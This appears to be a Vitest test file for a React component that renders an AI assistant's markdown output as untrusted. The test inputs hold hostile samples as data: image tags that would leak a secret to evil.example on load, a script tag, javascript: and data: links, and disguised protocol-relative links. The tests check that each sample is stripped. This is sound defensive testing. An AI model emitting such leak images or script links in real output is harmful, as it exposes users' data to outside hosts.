import { beforeEach, describe, expect, it, vi } from "vitest";
import { fireEvent, render, screen } from "@testing-library/react";
import { NextIntlClientProvider } from "next-intl";
import messages from "../messages/en.json";
import * as backStack from "@/lib/back-to-close-stack";
import { clearAssistantReturn, consumeAssistantReturn } from "@/lib/assistant-return";

const push = vi.fn();
vi.mock("@/i18n/navigation", () => ({
  useRouter: () => ({ push }),
}));

import { AssistantMarkdown } from "@/components/assistant/assistant-markdown";

// The markdown table's accessible name comes from the catalogue, so the component
// needs the intl provider.
function renderAssistantMarkdown(ui: React.ReactElement) {
  return render(
    <NextIntlClientProvider locale="en" messages={messages}>
      {ui}
    </NextIntlClientProvider>,
  );
}

describe("AssistantMarkdown (model output is untrusted)", () => {
  beforeEach(() => {
    push.mockClear();
    clearAssistantReturn();
  });

  it("never renders images — a remote image URL would leak data the moment it loads", () => {
    const { container } = renderAssistantMarkdown(
      <AssistantMarkdown
        text={"![x](https://evil.example/leak?d=secret) and <img src='https://evil.example/x'>"}
      />,
    );
    expect(container.querySelector("img")).toBeNull();
    expect(container.innerHTML).not.toContain("evil.example");
  });

  it("does not render raw HTML", () => {
    const { container } = renderAssistantMarkdown(
      <AssistantMarkdown text={"<script>alert(1)</script><b>bold</b> ok"} />,
    );
    expect(container.querySelector("script")).toBeNull();
    expect(container.querySelector("b")).toBeNull();
  });

  it("makes only http(s) and relative links clickable, hardened", () => {
    const { container } = renderAssistantMarkdown(
      <AssistantMarkdown
        text={
          "[web](https://example.com/a) [rel](/holdings) [js](javascript:alert(1)) [data](data:text/html,x) [proto](//evil.example)"
        }
      />,
    );
    const links = [...container.querySelectorAll("a")];
    expect(links.map((a) => a.getAttribute("href"))).toEqual([
      "https://example.com/a",
      "/holdings",
    ]);
    for (const a of links) {
      expect(a.getAttribute("target")).toBe("_blank");
      expect(a.getAttribute("rel")).toContain("noopener");
      expect(a.getAttribute("rel")).toContain("noreferrer");
    }
    // The unsafe ones keep their text but are not links.
    expect(container.textContent).toContain("js");
    expect(container.textContent).toContain("proto");
  });

  it("renders GFM tables and lists", () => {
    const { container } = renderAssistantMarkdown(
      <AssistantMarkdown text={"| A | B |\n|---|---|\n| 1 | 2 |\n\n- one\n- two"} />,
    );
    expect(container.querySelectorAll("table th")).toHaveLength(2);
    expect(container.querySelectorAll("li")).toHaveLength(2);
  });
  it("rejects entity-encoded protocol-relative, backslash and whitespace-led link targets", () => {
    const { container } = renderAssistantMarkdown(
      <AssistantMarkdown
        text={[
          "[a](/&#47;evil.example)",
          "[b](/&sol;evil.example)",
          "[c](&#47;/evil.example)",
          "[d](<\t//evil.example>)",
          "[e](<  //evil.example>)",
          "[f](/\\evil.example)",
        ].join("\n\n")}
      />,
    );
    for (const a of container.querySelectorAll("a")) {
      expect(a.getAttribute("href")).not.toMatch(/^\/\//); // never protocol-relative
      expect(a.getAttribute("href")).not.toMatch(/^\s/);
    }
  });

  it("drops reference-style images and never fetches through reference links", () => {
    const { container } = renderAssistantMarkdown(
      <AssistantMarkdown
        text={"![alt][ref]\n\n[click][ref]\n\n[ref]: https://evil.example/leak.png"}
      />,
    );
    expect(container.querySelector("img")).toBeNull();
    expect(container.innerHTML).not.toContain("<img");
  });

  it("autolinks stay click-only and hardened", () => {
    const { container } = renderAssistantMarkdown(
      <AssistantMarkdown text={"see https://example.com/x and <https://example.org>"} />,
    );
    for (const a of container.querySelectorAll("a")) {
      expect(a.getAttribute("rel")).toContain("noopener");
      expect(a.getAttribute("referrerpolicy")).toBe("no-referrer");
    }
  });

  it("navigates in-app and sets the return marker for strict /transactions/import/<uuid> links", () => {
    const uuid = "550e8400-e29b-41d4-a716-446655440000";
    const onLeave = vi.fn();
    const suppressSpy = vi.spyOn(backStack, "suppressNextHistoryBack");
    window.history.replaceState({}, "", "/en/holdings?scope=all");

    renderAssistantMarkdown(
      <AssistantMarkdown
        text={`[Review import](/transactions/import/${uuid}) or [Activity](/transactions) or [Ext](https://example.com)`}
        onLeave={onLeave}
      />,
    );

    const reviewLink = screen.getByRole("link", { name: "Review import" });
    expect(reviewLink).not.toHaveAttribute("target");
    expect(reviewLink).toHaveAttribute("href", `/transactions/import/${uuid}`);

    expect(screen.getByRole("link", { name: "Activity" })).toHaveAttribute("target", "_blank");
    expect(screen.getByRole("link", { name: "Ext" })).toHaveAttribute("target", "_blank");

    fireEvent.click(reviewLink);
    expect(suppressSpy).toHaveBeenCalledTimes(1);
    expect(onLeave).toHaveBeenCalledTimes(1);
    expect(push).toHaveBeenCalledWith(`/transactions/import/${uuid}`);
    expect(consumeAssistantReturn(uuid)).toBe("/holdings?scope=all");
    suppressSpy.mockRestore();
  });

  it("also accepts a same-origin review URL, while keeping non-exact or cross-origin URLs external", () => {
    const uuid = "550e8400-e29b-41d4-a716-446655440000";
    const sameOrigin = `${window.location.origin}/transactions/import/${uuid}`;

    renderAssistantMarkdown(
      <AssistantMarkdown
        text={[
          `[Same origin](${sameOrigin})`,
          `[With query](/transactions/import/${uuid}?x=1)`,
          `[With hash](/transactions/import/${uuid}#top)`,
          `[Not uuid](/transactions/import/not-a-uuid)`,
          `[Cross origin](https://evil.example/transactions/import/${uuid})`,
        ].join(" ")}
      />,
    );

    expect(screen.getByRole("link", { name: "Same origin" })).not.toHaveAttribute("target");
    for (const name of ["With query", "With hash", "Not uuid", "Cross origin"]) {
      expect(screen.getByRole("link", { name })).toHaveAttribute("target", "_blank");
    }
  });
});
